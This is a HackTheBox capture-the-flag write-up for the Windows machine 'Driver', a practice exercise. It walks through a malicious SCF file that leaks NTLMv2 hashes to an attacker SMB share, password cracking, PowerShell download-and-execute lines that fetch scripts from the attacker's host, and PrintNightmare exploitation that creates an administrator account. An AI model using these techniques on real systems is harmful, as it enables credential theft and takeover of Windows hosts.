---
title: "Driver HackTheBox Writeup: SCF Credential Capture and PrintNightmare"
description: >-
  Driver HackTheBox Easy Windows machine writeup covering Password Guessing, SCF
  Malicious File, Print Spooler Local Privilege Escalation (PrintNightmare)
  (CVE-2021-1675], with practical enumeration, ex
icon: windows
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
tags:
  - ctf-writeup
  - hackthebox
  - hackthebox-machine
  - windows
  - easy
  - driver
  - password-guessing
  - scf-malicious-file
  - penetration-testing
  - privilege-escalation
---

# Driver

{% embed url="https://app.hackthebox.com/machines/387" %}

{% hint style="warning" %}
**Skills:**

* Password Guessing
* SCF Malicious File
* Print Spooler Local Privilege Escalation (PrintNightmare) (CVE-2021-1675]
{% endhint %}

## Reconnaissance

**Workspace Setup:**

Set up the workspace by creating three folders to store important content, exploits, and Nmap reconnaissance results.

<figure><img src="../../../.gitbook/assets/image (2354).png" alt="" width="563"><figcaption></figcaption></figure>

**VPN Connectivity Check**

Check VPN connectivity to ensure stable communication with the target machine.

<figure><img src="../../../.gitbook/assets/image (2355).png" alt="" width="563"><figcaption></figcaption></figure>

**Open Port Discovery with Nmap:** Exploring open ports and exporting in the "allPorts" file in the Nmap directory:

```bash
nmap --open -sS -n -Pn --min-rate 5000 -vvv 10.10.10.106 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (2356).png" alt=""><figcaption></figcaption></figure>

**Analysis of open ports with extractport:**

Using the extractport function to in a concise format display open ports and copy them to the clipboard.

<figure><img src="../../../.gitbook/assets/image (2357).png" alt="" width="563"><figcaption></figcaption></figure>

**Scan version of ports with Nmap:** Using Nmap to scan version of ports and extract information in "targeted" file:

```bash
nmap -sCV -p80,135,445 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (2358).png" alt=""><figcaption></figcaption></figure>

To resolve domain names to IP addresses via DNS, the domain name associated with its IP address is inserted into the `/etc/hosts` file:

<figure><img src="../../../.gitbook/assets/image (2360).png" alt="" width="563"><figcaption></figcaption></figure>

### Analysis of Port 80:

Port 80 hosts a web server with a connection panel.

<figure><img src="../../../.gitbook/assets/image (2359).png" alt=""><figcaption></figcaption></figure>

Analyzing with **WhatWeb** identifies a default user name: `admin`.

<figure><img src="../../../.gitbook/assets/image (2361).png" alt=""><figcaption></figcaption></figure>

Attempt to connect to `admin:admin` as an identifier.

### MFP Firmware Upadate center:

<figure><img src="../../../.gitbook/assets/image (2362).png" alt=""><figcaption></figcaption></figure>

The site offers a firmware download option. The message indicates:

> Select the printer template and download the corresponding firmware update on our file sharing. Our testing team will review the downloads manually and start testing soon.

<figure><img src="../../../.gitbook/assets/image (2363).png" alt=""><figcaption></figcaption></figure>

## Exploitation - SCF Malicious File :

Creating a malicious `.scf` file to capture a user's NTLMv2 when it opens:

```
[Shell]
Command=2
IconFile=//10.10.14.7/smbFolder/pentestlab.ico
[Taskbar]
Command=ToggleDesktop
```

Listening with **impacket** to capture NTLMv2:

```bash
impacket-smbserver smbFolder $(pwd) -smb2support
```

Capture the NTLMv2 hash for user `tony`.

<figure><img src="../../../.gitbook/assets/image (2366).png" alt=""><figcaption></figcaption></figure>

Crack the NTLM hash with **John**:

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt hash
```

`tony:liltony`

<figure><img src="../../../.gitbook/assets/image (2367).png" alt=""><figcaption></figcaption></figure>

## SMB and WinRM connection:

**Access verification** with CrackMapExec:

```bash
crackmapexec smb 10.10.10.106 -u 'tony' -p 'liltony'
```

<figure><img src="../../../.gitbook/assets/image (2368).png" alt=""><figcaption></figcaption></figure>

/_/_ WinRM/_/_ connection with CrackMapExec:

```bash
crackmapexec winrm 10.10.11.106 -u 'tony' -p 'liltony'
```

<figure><img src="../../../.gitbook/assets/image (2369).png" alt=""><figcaption></figcaption></figure>

**Take control with Evil-WinRM**:

```bash
evil-winrm -i 10.10.11.106 -u 'tony' -p 'liltony'
```

<figure><img src="../../../.gitbook/assets/{83DBB4B7-3735-441E-BAEC-536EB7A44ACD}.png" alt=""><figcaption></figcaption></figure>

### Flag user.txt:

<figure><img src="../../../.gitbook/assets/{83DBB4B7-3735-441E-BAEC-536EB7A44ACD}.png" alt=""><figcaption></figcaption></figure>

## Privilege Escalation :

### **1. Enumeration with PowerUp:**

* Downloading the **PowerUp.ps1** script on the attack machine and adding the `Invoke-AllChecks` command at the end to start all checks.

{% embed url="https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/refs/heads/dev/Privesc/PowerUp.ps1" %}

Transferring script to the victim machine via Python HTTP server:

```bash
python3 -m http.server 80
```

Performance on target machine:

```powershell
IEX(New-Object Net.WebClient).downloadString('http://10.10.14.7/PowerUp.ps1')
```

> **Result**: No relevant items found.

<figure><img src="../../../.gitbook/assets/image (1179).png" alt=""><figcaption></figcaption></figure>

### **2. Enumeration with winPEAS:**

{% embed url="https://github.com/peass-ng/PEASS-ng/releases/tag/20241101-6f46e855" %}

Transfer of tool **winPEASx64.exe** to victim machine:

`upload winPEASx64.exe`

<figure><img src="../../../.gitbook/assets/image (1180).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1181).png" alt=""><figcaption></figcaption></figure>

## **PrintNightmare Exploitation (CVE-2021-1675)**

A vulnerable **spoolsv** process is detected, listening on a TCP port.

<figure><img src="../../../.gitbook/assets/image (1182).png" alt=""><figcaption></figcaption></figure>

Using an exploit script for PrintNightmare, available on GitHub.

{% embed url="https://github.com/calebstewart/CVE-2021-1675" %}

<figure><img src="../../../.gitbook/assets/image (1184).png" alt=""><figcaption></figcaption></figure>

Here are the commands to execute:

1. **Transfer of script** to avoid blocking by Windows Defender:

```powershell
IEX(New-Object Net.WebClient).downloadString('http://10.10.14.7/CVE-2021-1675.ps1')
```

2. **Establishment of an administrator user** named `jordan`:

```powershell
Invoke-Nightmare -DriverName "Xerox" -NewUser "jordan" -NewPassword "jordan1234!$" 
```

<figure><img src="../../../.gitbook/assets/image (1185).png" alt=""><figcaption></figcaption></figure>

`jordan:jordan1234!$`

> **Status**: `jordan` user is now in the admin group.

<figure><img src="../../../.gitbook/assets/image (1187).png" alt=""><figcaption></figcaption></figure>

### Connection with Administrator Privileges

Machine connection via WinRM with **Evil-WinRM**:

```powershell
evil-winrm -i 10.10.11.106 -u 'jordan' -p 'jordan1234!$'
```

<figure><img src="../../../.gitbook/assets/image (1186).png" alt=""><figcaption></figcaption></figure>

### Flag root :)

<figure><img src="../../../.gitbook/assets/image (1188).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{4038B3C8-9E7D-4907-9CE6-B5E611D5FA88}.png" alt="" width="521"><figcaption></figcaption></figure>
